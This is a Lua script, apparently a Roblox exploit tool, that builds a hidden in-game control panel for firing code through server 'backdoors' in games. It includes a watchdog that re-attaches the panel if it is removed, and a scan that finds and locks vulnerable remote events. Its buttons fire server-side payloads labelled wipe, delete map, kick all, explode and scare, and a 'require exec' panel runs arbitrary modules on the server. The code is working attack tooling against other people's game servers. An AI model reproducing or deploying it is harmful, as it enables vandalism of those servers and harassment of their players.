	g.ResetOnSpawn = false
	g.IgnoreGuiInset = true
	g.DisplayOrder = 999999
	pcall(function() g.ZIndexBehavior = Enum.ZIndexBehavior.Global end)

	local function tryParent(target)
		if not target then return false end
		local ok = pcall(function() g.Parent = target end)
		return ok and g.Parent ~= nil
	end

	local function getPlayerGui()
		local pg = localPlr:FindFirstChildOfClass("PlayerGui")
		if not pg then pcall(function() pg = localPlr:WaitForChild("PlayerGui", 5) end) end
		return pg
	end

	-- 1) gethui - best, invisible to game
	if not (gethui and tryParent(gethui())) then
		-- 2) syn protect then CoreGui
		pcall(function() if syn and syn.protect_gui then syn.protect_gui(g) end end)
		if not tryParent(game:GetService("CoreGui")) then
			-- 3) standalone protect_gui
			pcall(function() if protect_gui then protect_gui(g) end end)
			if not tryParent(game:GetService("CoreGui")) then
				-- 4) PlayerGui fallback
				tryParent(getPlayerGui())
			end
		end
	end

	gui = g
end

-- watchdog: if gui parent gets cleared, re-parent without destroying children
task.spawn(function()
	while task.wait(1) do
		if gui and not gui.Parent then
			pcall(function()
				if gethui then
					gui.Parent = gethui()
				else
					gui.Parent = game:GetService("CoreGui")
				end
			end)
			if not gui.Parent then
				pcall(function() gui.Parent = localPlr:FindFirstChildOfClass("PlayerGui") end)
			end
		end
	end
end)

local floatBtn = Instance.new("TextButton", gui)
floatBtn.Name = "1hfloat"
floatBtn.Size = UDim2.new(0, 62, 0, 24)
floatBtn.Position = UDim2.new(1, -70, 0.5, -12)
floatBtn.BackgroundColor3 = Color3.fromRGB(18, 8, 8)
floatBtn.Text = "1H SHITZ"
floatBtn.TextColor3 = Color3.fromRGB(220, 50, 50)
floatBtn.TextSize = 11
floatBtn.Font = Enum.Font.GothamBold
floatBtn.BorderSizePixel = 0
floatBtn.ZIndex = 20
Instance.new("UICorner", floatBtn).CornerRadius = UDim.new(0, 5)
local fstr = Instance.new("UIStroke", floatBtn)
fstr.Color = Color3.fromRGB(180, 20, 20)
fstr.Thickness = 1.2

task.spawn(function()
	while floatBtn and floatBtn.Parent do
		Tweens:Create(fstr, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Thickness = 2.5}):Play()
		task.wait(0.7)
		Tweens:Create(fstr, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Thickness = 1}):Play()
		task.wait(0.7)
	end
end)

do
	local drag, ds, dp
	floatBtn.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			drag = true ds = i.Position dp = floatBtn.Position
		end
	end)
	UserInput.InputChanged:Connect(function(i)
		if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - ds
			floatBtn.Position = UDim2.new(dp.X.Scale, dp.X.Offset + d.X, dp.Y.Scale, dp.Y.Offset + d.Y)
		end
	end)
	UserInput.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then drag = false end
	end)
end

local main = Instance.new("Frame", gui)
main.Name = "mf"
main.Size = UDim2.new(0, 248, 0, 346)
main.Position = UDim2.new(0, 10, 0, 36)
main.BackgroundColor3 = Color3.fromRGB(15, 13, 13)
main.BorderSizePixel = 0
main.Active = true
main.Visible = false
main.ZIndex = 15
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 8)
local mstr = Instance.new("UIStroke", main)
mstr.Color = Color3.fromRGB(180, 16, 16)
mstr.Thickness = 1

local tbar = Instance.new("Frame", main)
tbar.Size = UDim2.new(1, 0, 0, 28)
tbar.BackgroundColor3 = Color3.fromRGB(20, 8, 8)
tbar.BorderSizePixel = 0
tbar.ZIndex = 16
Instance.new("UICorner", tbar).CornerRadius = UDim.new(0, 8)

local tlbl = Instance.new("TextLabel", tbar)
tlbl.Size = UDim2.new(1, -38, 1, 0)
tlbl.Position = UDim2.new(0, 8, 0, 0)
tlbl.BackgroundTransparency = 1
tlbl.Text = "1H SHITZ"
tlbl.TextColor3 = Color3.fromRGB(230, 45, 45)
tlbl.TextSize = 13
tlbl.Font = Enum.Font.GothamBold
tlbl.TextXAlignment = Enum.TextXAlignment.Left
tlbl.ZIndex = 16

local xbtn = Instance.new("TextButton", tbar)
xbtn.Size = UDim2.new(0, 22, 0, 20)
xbtn.Position = UDim2.new(1, -26, 0, 6)
xbtn.BackgroundColor3 = Color3.fromRGB(130, 18, 18)
xbtn.Text = "x"
xbtn.TextColor3 = Color3.new(1,1,1)
xbtn.TextSize = 11
xbtn.Font = Enum.Font.GothamBold
xbtn.BorderSizePixel = 0
xbtn.ZIndex = 17
Instance.new("UICorner", xbtn).CornerRadius = UDim.new(0, 4)
xbtn.MouseButton1Click:Connect(function() main.Visible = false end)

local stlbl = Instance.new("TextLabel", main)
stlbl.Size = UDim2.new(1, -16, 0, 16)
stlbl.Position = UDim2.new(0, 8, 0, 34)
stlbl.BackgroundTransparency = 1
stlbl.Text = "press scan to start"
stlbl.TextColor3 = Color3.fromRGB(100, 100, 105)
stlbl.TextSize = 10
stlbl.Font = Enum.Font.Gotham
stlbl.TextXAlignment = Enum.TextXAlignment.Left
stlbl.ZIndex = 16

local sep = Instance.new("Frame", main)
sep.Size = UDim2.new(1, -16, 0, 1)
sep.Position = UDim2.new(0, 8, 0, 53)
sep.BackgroundColor3 = Color3.fromRGB(45, 14, 14)
sep.BorderSizePixel = 0
sep.ZIndex = 16

local function mkbtn(txt, x, y, w, h, col)
	w = w or 124
	h = h or 32
	col = col or Color3.fromRGB(26, 24, 24)
	local b = Instance.new("TextButton", main)
	b.Size = UDim2.new(0, w, 0, h)
	b.Position = UDim2.new(0, x, 0, y)
	b.BackgroundColor3 = col
	b.TextColor3 = Color3.fromRGB(210, 205, 205)
	b.TextSize = 11
	b.Text = txt
	b.Font = Enum.Font.GothamBold
	b.BorderSizePixel = 0
	b.ZIndex = 16
	Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
	local bs = Instance.new("UIStroke", b)
	bs.Color = Color3.fromRGB(55, 22, 22)
	bs.Thickness = 1
	b.MouseEnter:Connect(function()
		Tweens:Create(b, TweenInfo.new(0.1), {
			BackgroundColor3 = Color3.fromRGB(math.min(col.R*255+18,255), math.min(col.G*255+6,255), math.min(col.B*255+6,255))
		}):Play()
	end)
	b.MouseLeave:Connect(function()
		Tweens:Create(b, TweenInfo.new(0.1), {BackgroundColor3 = col}):Play()
	end)
	b.MouseButton1Click:Connect(function()
		Tweens:Create(b, TweenInfo.new(0.05), {BackgroundColor3 = Color3.fromRGB(140,30,30)}):Play()
		task.delay(0.1, function() Tweens:Create(b, TweenInfo.new(0.08), {BackgroundColor3 = col}):Play() end)
	end)
	return b
end

local BW = 232
local noLockBtn  = mkbtn("NO LOCK SCAN",    8,  58, 110, 26, Color3.fromRGB(12, 40, 65))
local scanBtn    = mkbtn("SCAN + LOCK",   126,  58, 114, 26, Color3.fromRGB(16, 55, 16))
local skyBtn     = mkbtn("1H SKY",          8,  92, 108, 26)
local mapBtn     = mkbtn("1H MAP",       128,  92, 112, 26)
local virusBtn   = mkbtn("1H VIRUS",        8, 126, 108, 26, Color3.fromRGB(42, 14, 42))
local lightsBtn  = mkbtn("1H LIGHTS",    128, 126, 112, 26)
local wipeBtn    = mkbtn("1H WIPE",         8, 160, 108, 26, Color3.fromRGB(50, 12, 12))
local explodeBtn = mkbtn("1H EXPLODE",   128, 160, 112, 26, Color3.fromRGB(55, 24, 6))
local bringBtn   = mkbtn("1H BRING ALL",    8, 194, 108, 26)
local deleteBtn  = mkbtn("1H DELETE MAP",128, 194, 112, 26, Color3.fromRGB(42, 12, 12))
local banBtn     = mkbtn("1H KICK ALL",     8, 228, 108, 26, Color3.fromRGB(62, 8, 8))
local scareBtn   = mkbtn("1H SCARE",     128, 228, 112, 26, Color3.fromRGB(55, 18, 4))
local shutBtn    = mkbtn("ANTI SHUTDOWN",   8, 262, BW, 26, Color3.fromRGB(14, 30, 55))
local reqBtn     = mkbtn("REQUIRE EXEC",    8, 296, BW, 26, Color3.fromRGB(12, 24, 55))

local footLbl = Instance.new("TextLabel", main)
footLbl.Size = UDim2.new(1, -16, 0, 14)
footLbl.Position = UDim2.new(0, 8, 1, -18)
footLbl.BackgroundTransparency = 1
footLbl.Text = "1H SHITZ | serverside tool"
footLbl.TextColor3 = Color3.fromRGB(45, 45, 48)
footLbl.TextSize = 9
footLbl.Font = Enum.Font.Gotham
footLbl.TextXAlignment = Enum.TextXAlignment.Center
footLbl.ZIndex = 16

do
	local drag, ds, dp
	tbar.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			drag = true ds = i.Position dp = main.Position
		end
	end)
	UserInput.InputChanged:Connect(function(i)
		if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - ds
			main.Position = UDim2.new(dp.X.Scale, dp.X.Offset + d.X, dp.Y.Scale, dp.Y.Offset + d.Y)
		end
	end)
	UserInput.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then drag = false end
	end)
end

floatBtn.MouseButton1Click:Connect(function() main.Visible = not main.Visible end)
UserInput.InputBegan:Connect(function(i, p)
	if i.KeyCode == Enum.KeyCode.LeftAlt and not p then
		main.Visible = not main.Visible
	end
end)

-- Require panel
local reqPanel = Instance.new("Frame", gui)
reqPanel.Name = "reqpanel"
reqPanel.Size = UDim2.new(0, 280, 0, 220)
reqPanel.Position = UDim2.new(0, 10, 0, 36)
reqPanel.BackgroundColor3 = Color3.fromRGB(12, 12, 18)
reqPanel.BorderSizePixel = 0
reqPanel.Active = true
reqPanel.Visible = false
reqPanel.ZIndex = 20
Instance.new("UICorner", reqPanel).CornerRadius = UDim.new(0, 8)
Instance.new("UIStroke", reqPanel).Color = Color3.fromRGB(25, 40, 140)

local rptbar = Instance.new("Frame", reqPanel)
rptbar.Size = UDim2.new(1, 0, 0, 30)
rptbar.BackgroundColor3 = Color3.fromRGB(10, 10, 20)
rptbar.BorderSizePixel = 0
rptbar.ZIndex = 21
Instance.new("UICorner", rptbar).CornerRadius = UDim.new(0, 8)

local rptlbl = Instance.new("TextLabel", rptbar)
rptlbl.Size = UDim2.new(1, -30, 1, 0)
rptlbl.Position = UDim2.new(0, 8, 0, 0)
rptlbl.BackgroundTransparency = 1
rptlbl.Text = "REQUIRE EXEC"
rptlbl.TextColor3 = Color3.fromRGB(80, 120, 255)
rptlbl.TextSize = 11
rptlbl.Font = Enum.Font.GothamBold
rptlbl.TextXAlignment = Enum.TextXAlignment.Left
rptlbl.ZIndex = 21

local rpclose = Instance.new("TextButton", rptbar)
rpclose.Size = UDim2.new(0, 22, 0, 20)
rpclose.Position = UDim2.new(1, -26, 0, 5)
rpclose.BackgroundColor3 = Color3.fromRGB(60, 20, 80)
rpclose.Text = "x"
rpclose.TextColor3 = Color3.new(1,1,1)
rpclose.TextSize = 11
rpclose.Font = Enum.Font.GothamBold
rpclose.BorderSizePixel = 0
rpclose.ZIndex = 22
Instance.new("UICorner", rpclose).CornerRadius = UDim.new(0, 4)
rpclose.MouseButton1Click:Connect(function()
	reqPanel.Visible = false
	main.Visible = true
end)

local dclbl = Instance.new("TextLabel", reqPanel)
dclbl.Size = UDim2.new(1, -16, 0, 14)
dclbl.Position = UDim2.new(0, 8, 0, 34)
dclbl.BackgroundTransparency = 1
dclbl.Text = "fires require() serverside through backdoor"
dclbl.TextColor3 = Color3.fromRGB(60, 80, 160)
dclbl.TextSize = 9
dclbl.Font = Enum.Font.Gotham
dclbl.TextXAlignment = Enum.TextXAlignment.Left
dclbl.ZIndex = 21

local reqBoxFrame = Instance.new("Frame", reqPanel)
reqBoxFrame.Size = UDim2.new(1, -16, 0, 85)
reqBoxFrame.Position = UDim2.new(0, 8, 0, 52)
reqBoxFrame.BackgroundColor3 = Color3.fromRGB(8, 8, 14)
reqBoxFrame.BorderSizePixel = 0
reqBoxFrame.ZIndex = 21
Instance.new("UICorner", reqBoxFrame).CornerRadius = UDim.new(0, 5)
Instance.new("UIStroke", reqBoxFrame).Color = Color3.fromRGB(30, 40, 100)

local reqBox = Instance.new("TextBox", reqBoxFrame)
reqBox.Size = UDim2.new(1, -8, 1, -8)
reqBox.Position = UDim2.new(0, 4, 0, 4)
reqBox.BackgroundTransparency = 1
reqBox.TextColor3 = Color3.fromRGB(180, 200, 255)
reqBox.PlaceholderText = "require(id) or require(id).load('name')"
reqBox.PlaceholderColor3 = Color3.fromRGB(50, 55, 80)
reqBox.TextSize = 11
reqBox.Font = Enum.Font.Gotham
reqBox.TextXAlignment = Enum.TextXAlignment.Left
reqBox.TextYAlignment = Enum.TextYAlignment.Top
reqBox.MultiLine = true
reqBox.TextWrapped = true
reqBox.ClearTextOnFocus = false
reqBox.ZIndex = 22
reqBox.Text = ""

local reqStatus = Instance.new("TextLabel", reqPanel)
reqStatus.Size = UDim2.new(1, -16, 0, 14)
reqStatus.Position = UDim2.new(0, 8, 0, 142)
reqStatus.BackgroundTransparency = 1
reqStatus.Text = ""
reqStatus.TextColor3 = Color3.fromRGB(100, 105, 115)
reqStatus.TextSize = 10
reqStatus.Font = Enum.Font.Gotham
reqStatus.TextXAlignment = Enum.TextXAlignment.Left
reqStatus.ZIndex = 21

local execBtn = Instance.new("TextButton", reqPanel)
execBtn.Size = UDim2.new(0, 126, 0, 28)
execBtn.Position = UDim2.new(0, 8, 0, 160)
execBtn.BackgroundColor3 = Color3.fromRGB(14, 38, 100)
execBtn.Text = "EXECUTE"
execBtn.TextColor3 = Color3.fromRGB(80, 140, 255)
execBtn.TextSize = 11
execBtn.Font = Enum.Font.GothamBold
execBtn.BorderSizePixel = 0
execBtn.ZIndex = 22
Instance.new("UICorner", execBtn).CornerRadius = UDim.new(0, 6)
Instance.new("UIStroke", execBtn).Color = Color3.fromRGB(30, 60, 180)

local clearBtn = Instance.new("TextButton", reqPanel)
clearBtn.Size = UDim2.new(0, 126, 0, 28)
clearBtn.Position = UDim2.new(0, 146, 0, 160)
clearBtn.BackgroundColor3 = Color3.fromRGB(22, 18, 30)
clearBtn.Text = "CLEAR"
clearBtn.TextColor3 = Color3.fromRGB(130, 100, 180)
clearBtn.TextSize = 11
clearBtn.Font = Enum.Font.GothamBold
clearBtn.BorderSizePixel = 0
clearBtn.ZIndex = 22
Instance.new("UICorner", clearBtn).CornerRadius = UDim.new(0, 6)

do
	local drag, ds, dp
	rptbar.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			drag = true ds = i.Position dp = reqPanel.Position
		end
	end)
	UserInput.InputChanged:Connect(function(i)
		if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - ds
			reqPanel.Position = UDim2.new(dp.X.Scale, dp.X.Offset + d.X, dp.Y.Scale, dp.Y.Offset + d.Y)
		end
	end)
	UserInput.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then drag = false end
	end)
end

local _storedReq = ""
reqBox:GetPropertyChangedSignal("Text"):Connect(function()
	if reqBox.Text ~= "" then _storedReq = reqBox.Text end
end)

execBtn.MouseButton1Click:Connect(function()
	local raw = (_storedReq ~= "" and _storedReq or reqBox.Text):match("^%s*(.-)%s*$") or ""
	if raw == "" then
		reqStatus.Text = "paste a require script first"
		reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
		return
	end
	if #backdoors == 0 then
		reqStatus.Text = "scan first to find a backdoor"
		reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
		return
	end
	task.spawn(function()
		local toFire
		local numId = raw:match("^%s*(%d+)%s*$")
		if numId then
			toFire = "require(" .. numId .. ")"
		elseif raw:match("^require%s*%(") then
			toFire = raw
		elseif raw:match("^%d+") then
			local id = raw:match("^%d+")
			local rest = raw:sub(#id+1):match("^%s*(.*)") or ""
			toFire = "require(" .. id .. ")" .. rest
		else
			reqStatus.Text = "not a valid require"
			reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
			return
		end
		copyDiscord()
		reqStatus.Text = "firing..."
		reqStatus.TextColor3 = Color3.fromRGB(230, 195, 40)
		local fired = false
		for _, r in ipairs(backdoors) do
			pcall(function()
				if r:IsA("RemoteEvent") then
					r:FireServer(toFire) fired = true
				elseif r:IsA("RemoteFunction") then
					task.spawn(function() pcall(function() r:InvokeServer(toFire) end) end) fired = true
				end
			end)
		end
		if fired then
			reqStatus.Text = "require fired! dc copied"
			reqStatus.TextColor3 = Color3.fromRGB(70, 200, 70)
		else
			reqStatus.Text = "all doors dead, rescan"
			reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
		end
		_storedReq = ""
	end)
end)

clearBtn.MouseButton1Click:Connect(function()
	reqBox.Text = ""
	reqStatus.Text = ""
	_storedReq = ""
end)

reqBtn.MouseButton1Click:Connect(function()
	reqPanel.Visible = not reqPanel.Visible
	if reqPanel.Visible then main.Visible = false end
end)

local function fire(code, tag)
	if #backdoors == 0 then
		stlbl.Text = "no backdoor found, scan first"
		stlbl.TextColor3 = Color3.fromRGB(230, 60, 60)
		return
	end
	fireAllDoors(code)
	stlbl.Text = tag .. " done (" .. #backdoors .. ")"
	stlbl.TextColor3 = Color3.fromRGB(70, 200, 70)
end

-- all action buttons (everything except scan btns) — disable until scan finishes
local actionBtns = {skyBtn,mapBtn,virusBtn,lightsBtn,wipeBtn,explodeBtn,bringBtn,deleteBtn,banBtn,scareBtn,shutBtn,reqBtn}
-- store each button's original background color so we can restore it
local btnOrigColor = {}
for _, b in pairs(actionBtns) do
	btnOrigColor[b] = b.BackgroundColor3
end

local function setActionBtnsEnabled(enabled)
	for _, b in pairs(actionBtns) do
		b.Active = enabled
		if enabled then
			-- bright: restore original color but lighten it
			local orig = btnOrigColor[b] or Color3.fromRGB(26,24,24)
			local r = math.min(orig.R * 255 + 40, 255)
			local g2 = math.min(orig.G * 255 + 40, 255)
			local b2 = math.min(orig.B * 255 + 40, 255)
			b.BackgroundColor3 = Color3.fromRGB(r, g2, b2)
			b.TextColor3 = Color3.fromRGB(230, 225, 225)
			local bs = b:FindFirstChildOfClass("UIStroke")
			if bs then bs.Color = Color3.fromRGB(180, 60, 60) end
		else
			-- dim: dark grey, unclickable look
			b.BackgroundColor3 = Color3.fromRGB(18, 18, 18)
			b.TextColor3 = Color3.fromRGB(50, 50, 50)
			local bs = b:FindFirstChildOfClass("UIStroke")
			if bs then bs.Color = Color3.fromRGB(25, 25, 25) end
		end
	end
end
setActionBtnsEnabled(false) -- locked on start until scan completes

local function doScan(withLock)
	if scanning then return end
	local activeBtn = withLock and scanBtn or noLockBtn
	local otherBtn  = withLock and noLockBtn or scanBtn
	stlbl.Text = "scanning..."
	stlbl.TextColor3 = Color3.fromRGB(230, 195, 40)
	activeBtn.Text = "scanning..."
	otherBtn.Active = false
	otherBtn.TextColor3 = Color3.fromRGB(80, 80, 80)
	setActionBtnsEnabled(false)
	backdoors = {}
	scan(
		function(n)
			otherBtn.Active = true
			otherBtn.TextColor3 = Color3.fromRGB(210, 205, 205)
			if n > 0 then
				main.Visible = true
				setActionBtnsEnabled(true) -- unlock all buttons now
				if withLock then
					stlbl.Text = "finished! locked " .. n .. " backdoor" .. (n ~= 1 and "s" or "")
					activeBtn.Text = "locked " .. n
					activeBtn.BackgroundColor3 = Color3.fromRGB(12, 78, 12)
				else
					stlbl.Text = "finished! found " .. n .. " backdoor" .. (n ~= 1 and "s" or "") .. " (no lock)"
					activeBtn.Text = "found " .. n
					activeBtn.BackgroundColor3 = Color3.fromRGB(12, 50, 78)
				end
				stlbl.TextColor3 = Color3.fromRGB(70, 200, 70)
			else
				-- nothing found: keep buttons locked, let them rescan
				stlbl.Text = "nothing found — try scanning again"
				stlbl.TextColor3 = Color3.fromRGB(230, 60, 60)
				activeBtn.Text = withLock and "SCAN + LOCK" or "NO LOCK SCAN"
				activeBtn.BackgroundColor3 = Color3.fromRGB(62, 12, 12)
			end
		end,
		function(n)
			if n == "checking" then
				stlbl.Text = "checking responses..."
				stlbl.TextColor3 = Color3.fromRGB(230, 195, 40)
			else
				-- found something - update label right away so it doesn't look stuck
				stlbl.Text = "found " .. tostring(n) .. " backdoor" .. (n ~= 1 and "s" or "") .. "..."
				stlbl.TextColor3 = Color3.fromRGB(130, 220, 80)
				activeBtn.Text = "found " .. n .. "..."
			end
		end,
		withLock
	)
end

noLockBtn.MouseButton1Click:Connect(function() doScan(false) end)
scanBtn.MouseButton1Click:Connect(function()   doScan(true)  end)

skyBtn.MouseButton1Click:Connect(function()     fire(codeSky(),    "sky")       end)
mapBtn.MouseButton1Click:Connect(function()     fire(codeMap(),    "map")       end)
virusBtn.MouseButton1Click:Connect(function()   fire(VIRUS,        "virus")     end)
lightsBtn.MouseButton1Click:Connect(function()  fire(LIGHTS,       "lights")    end)
wipeBtn.MouseButton1Click:Connect(function()    fire(WIPE,         "wipe")      end)
explodeBtn.MouseButton1Click:Connect(function() fire(EXPLODE,      "explode")   end)
bringBtn.MouseButton1Click:Connect(function()   fire(codeBring(),  "bring")     end)
deleteBtn.MouseButton1Click:Connect(function()  fire(DELETE,       "delete")    end)
shutBtn.MouseButton1Click:Connect(function()    fire(ANTISHUTDOWN, "anti-shut") end)
banBtn.MouseButton1Click:Connect(function()     fire(BAN,          "ban")       end)
scareBtn.MouseButton1Click:Connect(function()   fire(SCARE,        "scare")     end)
